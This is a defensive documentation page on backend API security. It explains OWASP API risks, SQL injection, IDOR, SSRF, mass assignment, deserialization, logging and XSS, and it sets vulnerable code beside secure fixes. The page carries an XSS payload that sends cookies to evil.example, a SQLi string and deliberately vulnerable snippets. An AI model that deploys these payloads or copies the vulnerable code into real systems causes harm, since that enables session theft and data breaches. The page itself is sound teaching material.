.. _backend-security-vulnerabilities:
.. _web-security-threats:

Backend Security Vulnerabilities and Defenses
=============================================

Overview
--------

Every backend API and distributed service accepts untrusted data across HTTP
headers, query parameters, URL path variables, and serialized JSON request
bodies. A working API is not necessarily a secure API: building resilient
systems requires protecting identity, data, and infrastructure against
structural vulnerabilities.

Overlooked security checks at runtime allow attackers to manipulate database
execution trees, bypass object authorization boundaries, pivot into internal
private subnets, escalate user roles, execute arbitrary code, or extract
sensitive credentials from application logs.

.. figure:: assets/backend-security-vulnerabilities-overview.svg
   :alt: Architectural defense map showing seven core backend security perimeters surrounding an API runtime: parameterized queries against SQL injection, MFA and session rotation against broken authentication, object ownership checks against IDOR and BOLA, egress restrictions against SSRF, DTO allowlists against mass assignment, safe schema parsers against insecure deserialization, and encryption with log redaction against sensitive data exposure.
   :align: center
   :width: 100%
   :class: topic-infographic

   Defense-in-depth architecture: seven core security perimeters protecting backend API services from exploitation.

For dedicated authentication mechanisms such as JWTs, OAuth 2.0, and
password hashing algorithms, see :doc:`Authentication and Authorization
<../authentication/index>`. For production launch audit checks, see
:doc:`Production Launch Checklist <production_launch_checklist>`.

.. _owasp-api-security-top-10:

OWASP API Security Top 10 (2023)
--------------------------------

The `OWASP API Security Top 10 <https://owasp.org/API-Security/>`__ catalogs the
most critical risks unique to modern APIs—where business logic, object
identifiers, and machine-readable contracts are exposed directly:

.. list-table:: OWASP API Security Top 10 (2023) Summary and Mitigations
   :header-rows: 1
   :widths: 12 28 32 28

   * - ID
     - Risk Category
     - Attack Mechanism
     - Primary Mitigation
   * - **API1**
     - Broken Object Level Authorization (BOLA / IDOR)
     - Caller alters object IDs (``/orders/4242``) to read or mutate another tenant's records.
     - Enforce object ownership/tenant scoping on every query (:ref:`web-security-bola`).
   * - **API2**
     - Broken Authentication
     - Credential stuffing, weak JWT validation (``alg: "none"``), unrotated tokens.
     - MFA, login rate limits, strict JWT validation, refresh token rotation (:doc:`../authentication/index`).
   * - **API3**
     - Broken Object Property Level Authorization
     - Excessive data exposure in responses or **mass assignment** updating protected fields like ``role``.
     - Separate request/response DTOs with explicit field allowlists (:ref:`web-security-mass-assignment`).
   * - **API4**
     - Unrestricted Resource Consumption
     - Unbounded pagination, missing payload size caps, or expensive queries exhausting CPU/memory.
     - Enforce rate limits, max ``limit`` caps, timeouts, and query cost budgets.
   * - **API5**
     - Broken Function Level Authorization (BFLA)
     - Standard user invokes privileged admin routes (``DELETE /admin/users/9``).
     - Centralize deny-by-default RBAC/ABAC checks on every route handler.
   * - **API6**
     - Unrestricted Access to Sensitive Business Flows
     - Automated bots scalp inventory, spam referrals, or abuse checkout flows at scale.
     - Device/behavioral signals, step-up verification, and per-flow throttling.
   * - **API7**
     - Server-Side Request Forgery (SSRF)
     - Attacker supplies internal or cloud metadata URLs (``169.254.169.254``) to server fetchers.
     - Scheme/host allowlists, DNS resolution checks, private CIDR blocks, egress proxy (:ref:`web-security-ssrf`).
   * - **API8**
     - Security Misconfiguration
     - Permissive CORS wildcards, verbose stack traces, missing TLS/HSTS, open debug endpoints.
     - Hardened security headers, explicit CORS origins, generic error envelopes.
   * - **API9**
     - Improper Inventory Management
     - Forgotten shadow, beta, or unpatched legacy API versions (``/v1``) left exposed.
     - Maintain an authoritative OpenAPI inventory, gateway routing governance, and formal retirement.
   * - **API10**
     - Unsafe Consumption of APIs
     - Blindly trusting data or redirects from third-party APIs or webhooks without validation.
     - Validate third-party payloads against schemas, enforce TLS, verify webhook signatures, and set timeouts.

SQL Injection (SQLi)
--------------------

**Mechanism:** When backend applications construct SQL statements through
string concatenation or formatting, user-supplied input alters the SQL parse
tree. An attacker supplying single quotes (``'``), boolean clauses (such as
``' OR 1=1 --``), or union commands can bypass authentication checks, mutate
tables, execute administrative database routines, or dump entire schemas.

.. legacy-anchor:: where-it-happens

SQL Injection Exposure Points
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

- Login and authentication database queries
- Search, sorting, and dynamic filtering endpoints
- Dynamic queries constructed using string concatenation or template interpolation

.. legacy-anchor:: vulnerable-versus-secure-implementation

SQL Injection: Vulnerable and Secure Implementations
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

.. figure:: assets/sql-injection-parameterized-query-defense.svg
   :alt: Comparison of SQL Injection vulnerability and defense. In the vulnerable flow, untrusted user input is concatenated directly into SQL syntax, altering the query parse tree and exposing the entire database. In the secure flow, prepared statements compile SQL structure beforehand, binding input strictly as literal data parameters that cannot execute commands.
   :align: center
   :width: 100%
   :class: topic-infographic

   SQL Injection: dynamic string concatenation parse tree alteration versus immutable parameterized query execution.

.. code-block:: java

   // VULNERABLE: Untrusted input becomes part of SQL grammar
   String sql = "SELECT id, email, role FROM users WHERE email = '" + email + "'";
   Statement stmt = connection.createStatement();
   ResultSet rs = stmt.executeQuery(sql);

   // SECURE: Prepared statement compiles SQL structure; input is bound strictly as data
   String sql = "SELECT id, email, role FROM users WHERE email = ?";
   PreparedStatement stmt = connection.prepareStatement(sql);
   stmt.setString(1, email);
   ResultSet rs = stmt.executeQuery();

In Python with SQLAlchemy or Psycopg:

.. code-block:: python

   # VULNERABLE: f-string interpolation into raw SQL
   cursor.execute(f"SELECT id, role FROM users WHERE email = '{email}'")

   # SECURE: Parameter placeholders bound separately by DB driver
   cursor.execute("SELECT id, role FROM users WHERE email = %(email)s", {"email": email})

.. legacy-anchor:: defenses

SQL Injection Defenses
~~~~~~~~~~~~~~~~~~~~~~

1. **Always use parameterized queries (prepared statements):** Separate code
   from data. The database driver compiles the query execution plan before
   binding parameters, treating input strictly as literal values.
2. **Use ORM parameter binding:** When using Hibernate, JPA, Django ORM, or
   SQLAlchemy, use standard filter APIs (``User.objects.filter(email=email)``)
   rather than raw string concatenation.
3. **Allowlist dynamic identifiers:** SQL parameters cannot bind table names,
   column names, or ``ASC``/``DESC`` sort directions. When allowing dynamic
   sorting or filtering, validate the client input against a strict
   server-side allowlist.
4. **Enforce least-privilege database roles:** Restrict the web application's
   database user so it cannot run DDL (``DROP``, ``ALTER``) or read schemas
   outside its bounded context.

Broken Authentication and Session Management
--------------------------------------------

**Mechanism:** Authentication failures occur when login, password storage,
token issuance, or session lifecycle controls are implemented insecurely.
Attackers exploit these weaknesses through credential stuffing, brute force,
session hijacking, and session fixation to impersonate legitimate users and
gain unauthorized access.

Common Mistakes
~~~~~~~~~~~~~~~

- Missing rate limiting or throttling on login, password reset, and token endpoints
- Storing session tokens in client-accessible ``localStorage`` or unhardened cookies
- Long-lived session tokens that cannot be revoked on the server
- Failing to rotate session identifiers upon successful authentication or privilege elevation

.. legacy-anchor:: id1

Authentication and Sessions: Vulnerable and Secure Implementations
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

.. figure:: assets/broken-authentication-session-defense.svg
   :alt: Comparison of authentication and session management security. In the vulnerable path, un-throttled logins, non-expiring tokens, and scripts reading cookies from local storage allow attackers to hijack accounts. In the secure path, MFA, login rate limiting, HttpOnly Secure SameSite cookies, session rotation, and server-side revocation protect user identity.
   :align: center
   :width: 100%
   :class: topic-infographic

   Broken Authentication: insecure token storage and replay versus MFA, rate limiting, and hardened session lifecycle.

.. code-block:: text

   # VULNERABLE: Cookie missing transport security flags; readable by JavaScript
   Set-Cookie: session=xyz12345;

   # SECURE: Hardened cookie flags restricting transport, JavaScript access, and cross-site leaks
   Set-Cookie: session=3a8f9c1b...; HttpOnly; Secure; SameSite=Lax; Max-Age=1800; Path=/

.. legacy-anchor:: id2

Authentication and Sessions Defenses
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

1. **Deliver cookies with ``HttpOnly``, ``Secure``, and ``SameSite=Lax``:**

   - ``HttpOnly``: Blocks client-side JavaScript from accessing cookies via
     ``document.cookie``, mitigating token theft through XSS.
   - ``Secure``: Ensures cookies are transmitted only over encrypted HTTPS
     connections.
   - ``SameSite=Lax`` (or ``Strict``): Prevents browsers from attaching cookies
     on cross-site state-changing requests, mitigating CSRF.

2. **Rotate session identifiers on privilege change:** Invalidate the existing
   session token and issue a fresh token immediately upon login, role elevation,
   or password change to prevent session fixation attacks.
3. **Enforce rate limiting and brute force protection:** Restrict login attempts
   per IP and per account (for example, maximum 5 attempts per minute) using
   Redis-backed token buckets or leaky buckets.
4. **Implement server-side session revocation:** Maintain active session IDs in
   a high-speed cache (such as Redis) with an explicit time-to-live (TTL). When
   a user logs out or changes credentials, purge the session key to invalidate
   all issued tokens instantly.
5. **Require Multi-Factor Authentication (MFA):** Add time-based one-time
   passwords (TOTP) or FIDO2/WebAuthn for sensitive operations and account
   access.

.. _web-security-bola:

Broken Object Level Authorization (IDOR / BOLA)
-----------------------------------------------

**Mechanism:** Insecure Direct Object References (IDOR), classified as Broken
Object Level Authorization (BOLA, OWASP API #1), happen when an endpoint accepts
a resource identifier from client input (such as ``GET /api/orders/4242``)
without verifying that the authenticated caller has permission to view or
mutate that specific object.

.. legacy-anchor:: id3

Object Authorization Exposure Points
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

- Viewing another user's orders, invoices, or receipts by incrementing IDs
- Accessing or downloading private documents and attachments
- Modifying profile records, payment methods, or settings belonging to another tenant

.. legacy-anchor:: id4

Object Authorization: Vulnerable and Secure Implementations
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

.. figure:: assets/idor-vulnerability-authorization-bypass.svg
   :alt: Insecure Direct Object Reference (IDOR) exploit lifecycle and authorization guard. An authenticated client tampers with the object identifier in an HTTP request. In the vulnerable handler, direct database lookup exfiltrates another user's private invoice. In the secure handler, server-side object ownership and tenant scope verification blocks unauthorized access and returns HTTP 404 to prevent resource enumeration.
   :align: center
   :width: 100%
   :class: topic-infographic

   Insecure Direct Object Reference (IDOR) attack lifecycle and server-side object-level access control defense.

.. code-block:: typescript

   // VULNERABLE: Direct database lookup using client-supplied identifier without ownership check
   app.get("/api/orders/:id", async (req, res) => {
     const order = await db.orders.findById(req.params.id);
     return res.json(order); // DATA LEAK: Any authenticated user can read any order!
   });

   // SECURE: Query scoped strictly to the authenticated caller's identity and tenant
   app.get("/api/orders/:id", async (req, res) => {
     const session = await getAuthenticatedSession(req);
     if (!session) return res.status(401).json({ error: "Unauthorized" });

     const order = await db.orders.findOne({
       where: {
         id: req.params.id,
         userId: session.userId,
         tenantId: session.tenantId,
       },
     });

     if (!order) {
       // Return 404 rather than 403 to prevent attackers from discovering which IDs exist
       return res.status(404).json({ error: "Order not found" });
     }

     return res.json(order);
   });

.. legacy-anchor:: id5

Object Authorization Defenses
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

1. **Authorize every protected resource operation:** Never rely solely on
   client UI hiding links or checking authentication status. Enforce object
   access control in every service and repository method.
2. **Scope queries by session identity:** Include tenant and user constraints
   directly in the database query (``WHERE id = :id AND user_id = :userId``)
   so the database engine cannot return unauthorized records.
3. **Use unpredictable identifiers (UUIDv4):** While not a substitute for
   authorization checks, using UUIDs or ULIDs prevents sequential ID
   enumeration attacks (scraping records via ``/orders/1``, ``/orders/2``).
4. **Return HTTP 404 instead of 403 on missing authorization:** Masking
   unauthorized records with a 404 response prevents resource enumeration,
   denying attackers confirmation that a resource identifier exists.

.. _web-security-ssrf:

Server-Side Request Forgery (SSRF)
----------------------------------

**Mechanism:** Server-Side Request Forgery occurs when a backend application
makes outbound network requests to a destination provided or influenced by
untrusted client input, without validating the URL destination or restricting
network egress. Attackers leverage the backend server as an unintended proxy
to scan internal VPC subnets, access non-routable services, or steal cloud
infrastructure credentials from cloud metadata endpoints (such as
``http://169.254.169.254/``).

.. legacy-anchor:: id6

SSRF Exposure Points
~~~~~~~~~~~~~~~~~~~~

- URL preview generators and link unfurlers
- Webhook testing, configuration, and notification dispatchers
- Import-from-URL features (uploading profile images, avatars, or CSV feeds)
- PDF/image rendering services converting remote URLs to assets

.. legacy-anchor:: id7

SSRF: Vulnerable and Secure Implementations
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

.. figure:: assets/ssrf-server-side-request-forgery-defense.svg
   :alt: Architectural diagram contrasting Server-Side Request Forgery vulnerability and mitigation. An attacker provides URLs targeting private internal subnets or cloud metadata services. The backend egress guard parses destination URLs, resolves DNS, and blocks requests targeting RFC 1918, loopback, and metadata IPs, while allowing approved public endpoints.
   :align: center
   :width: 100%
   :class: topic-infographic

   Server-Side Request Forgery: internal network pivoting versus DNS resolution checks and private IP egress filtering.

.. code-block:: python

   import socket
   import ipaddress
   from urllib.parse import urlparse
   import requests

   # VULNERABLE: Fetches whatever URL client sends
   def fetch_preview_vulnerable(user_url):
       return requests.get(user_url).text  # SSRF: can reach http://169.254.169.254/ or 10.0.0.5

   # SECURE: Strict scheme allowlist, DNS pre-flight resolution, and private CIDR block
   BLOCKED_NETWORKS = [
       ipaddress.ip_network("127.0.0.0/8"),      # Loopback
       ipaddress.ip_network("10.0.0.0/8"),       # RFC 1918 private
       ipaddress.ip_network("172.16.0.0/12"),    # RFC 1918 private
       ipaddress.ip_network("192.168.0.0/16"),   # RFC 1918 private
       ipaddress.ip_network("169.254.0.0/16"),   # Link-local / Cloud metadata
       ipaddress.ip_network("::1/128"),          # IPv6 loopback
       ipaddress.ip_network("fc00::/7"),         # IPv6 unique local
   ]

   def fetch_preview_secure(user_url):
       parsed = urlparse(user_url)
       if parsed.scheme not in ("http", "https"):
           raise ValueError("Unsupported scheme")

       # Resolve hostname to IP address before connection
       resolved_ips = socket.getaddrinfo(parsed.hostname, parsed.port or 80)
       for _, _, _, _, sockaddr in resolved_ips:
           ip = ipaddress.ip_address(sockaddr[0])
           if any(ip in net for net in BLOCKED_NETWORKS):
               raise PermissionError(f"Blocked private network destination: {ip}")

       # Fetch with redirects disabled to prevent DNS rebinding or 302 redirect bypass
       response = requests.get(user_url, allow_redirects=False, timeout=5)
       return response.text

.. legacy-anchor:: id8

SSRF Defenses
~~~~~~~~~~~~~

1. **Validate and resolve destination IPs before connecting:** Resolve the
   hostname via DNS and verify that none of the returned IP addresses fall
   into private, loopback, or link-local CIDR blocks.
2. **Block cloud metadata endpoints:** Restrict outbound traffic to
   ``169.254.169.254`` at the instance/container network level using local
   firewall rules (such as ``iptables``) or enforce AWS IMDSv2 (requiring a
   session token with maximum hop count 1).
3. **Use a dedicated egress proxy:** Direct all outbound server-initiated HTTP
   requests through an isolated egress proxy service (such as Squid or Smokescreen)
   configured with domain allowlists.
4. **Disable automatic HTTP redirect follows:** If an endpoint follows HTTP
   ``301``/``302`` redirects blindly, an attacker can supply an allowed public
   URL that redirects internally to ``http://169.254.169.254/``. Always re-validate
   the destination on every redirect hop.

.. _web-security-mass-assignment:

Mass Assignment (Object Binding Vulnerabilities)
------------------------------------------------

**Mechanism:** Mass assignment (also called over-posting or auto-binding) occurs
when a backend framework automatically binds untrusted client request parameters
(from JSON bodies or form data) directly to internal application objects or ORM
entities without restricting which properties clients may modify. Attackers
inject extra properties into their request payload (such as ``{"role": "admin"}``,
``{"is_verified": true}``, or ``{"balance": 100000}``) to modify protected attributes.

.. legacy-anchor:: id9

Mass Assignment Exposure Points
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

- User profile update endpoints (``PATCH /api/users/me``)
- Account registration forms
- Billing and subscription preference updates

.. legacy-anchor:: id10

Mass Assignment: Vulnerable and Secure Implementations
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

.. figure:: assets/mass-assignment-dto-allowlist-defense.svg
   :alt: Diagram showing how mass assignment vulnerabilities occur and how dedicated Data Transfer Objects protect backend models. In the vulnerable flow, an API binds all JSON keys directly to the database entity, letting an attacker escalate privileges by supplying role: admin. In the secure flow, an explicit DTO allowlist accepts the profile name while dropping unauthorized fields.
   :align: center
   :width: 100%
   :class: topic-infographic

   Mass Assignment: blind entity model mapping versus dedicated DTO schemas with field allowlists.

.. code-block:: java

   // VULNERABLE: Direct entity binding; binds all incoming JSON properties to the DB model
   @PutMapping("/users/{id}")
   public ResponseEntity<User> updateUser(@PathVariable Long id, @RequestBody Map<String, Object> body) {
       User user = userRepository.findById(id).orElseThrow();
       modelMapper.map(body, user); // An attacker supplying {"role": "admin"} becomes admin!
       userRepository.save(user);
       return ResponseEntity.ok(user);
   }

   // SECURE: Dedicated Data Transfer Object (DTO) declaring strictly allowed fields
   public record UpdateProfileDTO(
       @NotBlank @Size(max = 100) String name,
       @Size(max = 250) String bio
   ) {}

   @PutMapping("/users/{id}")
   public ResponseEntity<User> updateUser(@PathVariable Long id, @Valid @RequestBody UpdateProfileDTO dto) {
       User user = userRepository.findById(id).orElseThrow();
       user.setName(dto.name());
       user.setBio(dto.bio());
       userRepository.save(user);
       return ResponseEntity.ok(user);
   }

.. legacy-anchor:: id11

Mass Assignment Defenses
~~~~~~~~~~~~~~~~~~~~~~~~

1. **Use explicit Request DTOs:** Never bind incoming request bodies directly
   to JPA/Hibernate entities, Django models, or ActiveRecord classes. Map
   requests into dedicated schema objects (such as Java Records, Pydantic
   models, or Django REST Framework serializers).
2. **Enforce field allowlists:** Declare strictly which fields may be updated.
   Ignore or reject any undeclared fields received in request payloads.
3. **Make sensitive entity fields immutable:** Mark administrative fields
   (such as ``role``, ``is_superuser``, ``organization_id``, ``created_at``)
   as read-only at the ORM layer (for example, ``updatable = false`` in JPA
   annotations).

Insecure Deserialization
------------------------

**Mechanism:** Insecure deserialization occurs when untrusted serialized data
(in formats such as Java serialized objects, Python pickle, PHP serialization,
or polymorphic JSON/YAML) is reconstructed into application objects using unsafe
mechanisms. Attackers manipulate the serialized object stream to supply
malicious class gadget chains. When the deserializer parses the stream, it
triggers arbitrary constructors or methods (such as ``readObject()`` or
``__reduce__()``), resulting in Remote Code Execution (RCE) or arbitrary file
system writes.

.. legacy-anchor:: id12

Deserialization Exposure Points
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

- APIs accepting native serialized binary objects over HTTP or sockets
- RPC and message queue listeners (RabbitMQ, Kafka, JMS) deserializing untrusted payloads
- Caching layers (Redis, Memcached) caching serialized language objects
- JSON and YAML frameworks configured with unrestricted polymorphic type handling (e.g. Jackson default typing)

.. legacy-anchor:: id13

Deserialization: Vulnerable and Secure Implementations
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

.. figure:: assets/insecure-deserialization-dto-defense.svg
   :alt: Comparison of insecure deserialization vulnerability and defense. In the vulnerable path, native object deserialization or open polymorphic JSON typing allows attackers to instantiate arbitrary gadget classes, leading to Remote Code Execution. In the secure path, explicit DTO classes and input validation parse payloads strictly into known, safe data structures.
   :align: center
   :width: 100%
   :class: topic-infographic

   Insecure Deserialization: arbitrary gadget chain RCE versus static schema parsing and input validation.

.. code-block:: java

   // VULNERABLE: Native Java deserialization accepts arbitrary classes
   ObjectInputStream ois = new ObjectInputStream(inputStream);
   Object obj = ois.readObject(); // Gadget chains execute commands during parsing!

   // SECURE: Parse neutral JSON directly into known static DTO class
   ObjectMapper mapper = new ObjectMapper();
   // Do NOT enable open polymorphic typing (e.g. enableDefaultTyping is unsafe)
   UserDTO user = mapper.readValue(jsonString, UserDTO.class);
   validator.validate(user);

In Python:

.. code-block:: python

   # VULNERABLE: Python pickle can execute arbitrary system commands during loading
   import pickle
   data = pickle.loads(untrusted_bytes)  # RCE vulnerability!

   # SECURE: Use pure data formats with strict schema validation
   from pydantic import BaseModel

   class UserPayload(BaseModel):
       name: str
       email: str

   user = UserPayload.model_validate_json(untrusted_json_string)

.. legacy-anchor:: id14

Deserialization Defenses
~~~~~~~~~~~~~~~~~~~~~~~~

1. **Avoid native object serialization:** Do not accept Java ``Serializable``,
   Python ``pickle``, or PHP ``unserialize()`` payloads from untrusted clients.
   Standardize on neutral data interchange formats (JSON, Protocol Buffers).
2. **Disable open polymorphic type handling:** If using Jackson or FastJson,
   never configure unrestricted polymorphic typing (``enableDefaultTyping()``).
   Only allow type resolution against an explicit, narrow allowlist of trusted
   classes.
3. **Parse strictly into static DTO classes:** Always specify the exact target
   class type (``mapper.readValue(data, OrderDTO.class)``).
4. **Implement integrity checks:** If serialized data must be passed to clients
   (e.g., encrypted session cookies), sign it with a cryptographic HMAC so the
   server rejects tampered payloads before deserialization.

Sensitive Data Exposure and Insecure Logging
--------------------------------------------

**Mechanism:** Sensitive data exposure happens when private credentials, API
keys, tokens, or Personally Identifiable Information (PII) become accessible
through unencrypted transmission, verbose application logs, error stack traces,
or unencrypted storage. When developers log raw HTTP requests or database
queries, authentication secrets are written to centralized log aggregators,
converting operational logging into a data breach.

.. legacy-anchor:: id15

Sensitive Data Exposure Points
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

- Logging incoming HTTP headers (``Authorization: Bearer <real-token>``, ``Cookie: ...``)
- Writing user passwords, credit card numbers, or auth tokens to log aggregators
- Returning verbose database stack traces or SQL syntax errors in API responses
- Transmitting API traffic over unencrypted HTTP or storing backups without encryption at rest

.. legacy-anchor:: id16

Sensitive Data: Vulnerable and Secure Implementations
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

.. figure:: assets/sensitive-data-exposure-log-redaction.svg
   :alt: Architectural diagram illustrating sensitive data exposure prevention across transit, logging, and storage. In the vulnerable logging path, bearer tokens and passwords are recorded in application logs, creating a data breach. In the secure path, TLS protects data in transit, AES-256 protects database storage, and a logging interceptor redacts credentials while preserving request IDs and operational metrics.
   :align: center
   :width: 100%
   :class: topic-infographic

   Sensitive Data Exposure: credential exfiltration in application logs versus structured redaction and at-rest encryption.

.. code-block:: text

   # VULNERABLE LOG: Plaintext credentials recorded in centralized log store
   2026-11-14 20:30:15 INFO [http-nio-8080] c.e.a.RequestLogger:
     URI: /api/checkout
     Headers: Authorization: Bearer eyJhbGciOi... [REAL TOKEN]
     Body: {"cardNumber": "4111222233334444", "cvv": "123"}  <-- SEVERE DATA BREACH

   # SECURE LOG: Redacted diagnostics preserving operational troubleshooting context
   2026-11-14 20:30:15 INFO [http-nio-8080] c.e.a.RequestLogger:
     request_id: "req_98b42"
     method: "POST"
     uri: "/api/checkout"
     authorization: "[REDACTED]"
     status: 200
     duration_ms: 24

.. legacy-anchor:: id17

Sensitive Data Defenses
~~~~~~~~~~~~~~~~~~~~~~~

1. **Configure logging redaction filters:** Implement logging interceptors and
   filter masks that automatically replace values for keys like
   ``authorization``, ``password``, ``secret``, ``token``, and ``cardNumber``
   with ``[REDACTED]``.
2. **Log operational metadata instead of payloads:** Record request IDs, HTTP
   methods, status codes, user IDs, and execution latency. Avoid logging raw
   request or response bodies.
3. **Enforce HTTPS (TLS 1.2 / TLS 1.3):** Configure web servers with strict
   TLS ciphers and enable HTTP Strict Transport Security (HSTS) with
   ``Strict-Transport-Security: max-age=31536000; includeSubDomains``.
4. **Encrypt sensitive data at rest:** Use database column-level encryption or
   cloud managed keys (KMS AES-256) for stored secrets, authentication seeds,
   and database backups.
5. **Mask production errors:** Return generic JSON error envelopes (such as
   ``{"error": "Internal Server Error", "request_id": "req_42"}``) rather than
   raw exception messages, file paths, or SQL stack traces.

.. _browser-client-threats:
.. _xss-vs-csrf:
.. _xss:
.. _csrf:

Browser-Client Threats: XSS and CSRF
------------------------------------

In addition to pure backend and API perimeters, server-rendered applications and
cookie-authenticated web APIs must defend against browser-origin vulnerabilities.
While server-side injection targets the database or internal network, Cross-Site
Scripting (XSS) and Cross-Site Request Forgery (CSRF) exploit the client-side
trust boundaries established by web browsers.

.. figure:: assets/xss-vs-csrf-browser-threats-defense.svg
   :alt: Architectural comparison between Cross-Site Scripting (XSS) and Cross-Site Request Forgery (CSRF). For XSS, attacker-controlled JavaScript executes inside a trusted website origin to hijack sessions and exfiltrate data, prevented by context-aware output encoding, safe DOM APIs, and Content Security Policy. For CSRF, a logged-in browser is tricked into transmitting authenticated state-changing requests to a trusted site, prevented by anti-CSRF synchronizer tokens, SameSite cookies, and Origin verification. Bottom note clarifies that HttpOnly cookies protect against script cookie theft but cannot stop in-session XSS actions or CSRF on their own.
   :align: center
   :width: 100%
   :class: topic-infographic

   XSS vs. CSRF: trust boundaries, execution contexts, attack mechanics, and structural defenses.

XSS vs. CSRF: Core Architectural Differences
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

Although both XSS and CSRF target web applications and user sessions, they operate
via fundamentally inverted trust models:

- **XSS exploits the user's trust in the application:** The user's browser trusts
  the website (``https://app.example``) and executes any scripts delivered from that
  origin. The attacker injects malicious JavaScript into the application, tricking
  the victim's browser into executing attacker code within the trusted origin.
- **CSRF exploits the application's trust in the user's browser:** The backend
  application trusts incoming HTTP requests that carry the user's valid session
  cookies. The attacker lures the victim to an external site (``https://evil.example``)
  that silently triggers unauthorized requests to ``https://app.example``. The browser
  automatically appends the victim's ambient session cookies, tricking the server
  into executing state-changing actions.

.. list-table::
   :widths: 20 40 40
   :header-rows: 1

   * - Dimension
     - Cross-Site Scripting (XSS)
     - Cross-Site Request Forgery (CSRF)
   * - **Core Mechanism**
     - Malicious JavaScript executes *inside* your trusted origin.
     - Unwanted HTTP request transmitted *from* victim browser across origins.
   * - **Trust Exploited**
     - User trusts your application origin.
     - Application trusts the user's browser and ambient credentials.
   * - **Code Execution Location**
     - Target website DOM in victim's browser.
     - Attacker's external website (no attacker code runs on target site).
   * - **Attacker Capabilities**
     - Full DOM control, token exfiltration, keystroke logging, background API execution.
     - Blind action invocation (mutating POST/PUT/DELETE); cannot read response data.
   * - **Same-Origin Policy**
     - Ineffective (script runs *within* the application origin).
     - Protects response data from being read, but does not stop request dispatch.
   * - **Primary Defenses**
     - Context-aware output encoding, safe DOM APIs (``textContent``), Content Security Policy (CSP).
     - Anti-CSRF synchronizer tokens, ``SameSite=Lax/Strict`` cookies, Origin header verification.
   * - **HttpOnly Cookie Impact**
     - Blocks direct ``document.cookie`` theft; attacker can still issue in-session fetches.
     - Zero protection; browser transmits ``HttpOnly`` cookies on cross-origin requests.

Cross-Site Scripting (XSS)
~~~~~~~~~~~~~~~~~~~~~~~~~~

**Mechanism:** An application renders untrusted user input into HTML, DOM sinks
(such as ``innerHTML``), or JavaScript execution contexts without proper
escaping. Attacker JavaScript executes inside the victim's browser origin, where
it can read accessible cookies/storage, scrape sensitive DOM views, capture user
keystrokes, and issue authenticated API calls on the user's behalf.

XSS attacks generally fall into three categories:

1. **Stored (Persistent) XSS:** Malicious payload is permanently saved in the
   database (e.g., in user comments, profile fields, or audit logs) and executed
   every time another user views the stored record.
2. **Reflected (Non-Persistent) XSS:** Malicious payload is delivered in an HTTP
   request parameter (such as a search query or error message) and immediately
   reflected in the server response without storage.
3. **DOM-based XSS:** Vulnerability occurs entirely in client-side JavaScript when
   untrusted data from a source (e.g., ``location.search``, ``window.name``) is
   passed into an execution sink (e.g., ``innerHTML``, ``document.write``, ``eval``)
   without server involvement.

.. legacy-anchor:: id18

XSS: Vulnerable and Secure Implementations
^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^

In frontend JavaScript and DOM manipulation:

.. code-block:: javascript

   // VULNERABLE: Direct HTML sink parses and executes attacker script
   const userComment = "<img src=x onerror='fetch(\"https://evil.example/steal?c=\" + document.cookie)'>";
   document.getElementById("output").innerHTML = userComment;

   // SECURE: Safe DOM property treats input strictly as literal text
   document.getElementById("output").textContent = userComment;

   // SECURE: When rich HTML formatting is required, sanitize through an allowlist
   import DOMPurify from "dompurify";
   document.getElementById("output").innerHTML = DOMPurify.sanitize(userComment);

On the server, enforce a strict Content Security Policy (CSP) header with cryptographic
request nonces to disallow unauthorized inline scripts:

.. code-block:: http

   HTTP/1.1 200 OK
   Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-rAnd0m123'; object-src 'none'; base-uri 'self';
   X-Content-Type-Options: nosniff

.. legacy-anchor:: id19

XSS Defenses
^^^^^^^^^^^^

1. **Context-aware output encoding:** Escape user strings for the exact output
   context (HTML body text nodes, HTML attributes, JavaScript variables, URL query
   components). Modern template engines (React JSX, Thymeleaf, Django templates)
   auto-escape HTML text by default; avoid raw or unescaped rendering APIs
   (such as ``dangerouslySetInnerHTML`` or ``|safe``).
2. **Use safe DOM APIs:** Prefer ``element.textContent`` and ``document.createElement()``
   over raw HTML sinks like ``innerHTML``, ``outerHTML``, or ``document.write()``.
3. **Enforce Content Security Policy (CSP):** Restrict script execution via
   ``Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-<token>'``
   to block unauthorized inline scripts and disable dangerous ``eval()`` contexts.
4. **Mark session cookies ``HttpOnly``:** Prevent client-side JavaScript from
   reading sensitive authentication tokens via ``document.cookie``.
5. **Sanitize rich HTML uploads:** When users must submit formatted HTML (such as
   Markdown or blog entries), scrub dangerous tags and event handlers (such as
   ``<script>``, ``<iframe>``, or ``onerror=``) using a strict sanitizer library
   (such as DOMPurify in the browser or Bleach/nh3 in Python).

Cross-Site Request Forgery (CSRF)
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~

**Mechanism:** When a user holds an active authentication cookie, browsers
automatically attach that cookie on cross-origin requests triggered by external
sites. If a user visits ``evil.example`` while logged into ``bank.example``, a
hidden form or script on ``evil.example`` can silently trigger a state-changing
``POST`` request to ``bank.example/api/transfer``. Because the browser automatically
attaches the user's session cookie, the server processes the forged request as
authorized unless structural anti-CSRF protections are enforced.

.. legacy-anchor:: id20

CSRF: Vulnerable and Secure Implementations
^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^

In a vulnerable application, mutating endpoints accept ambient browser cookies
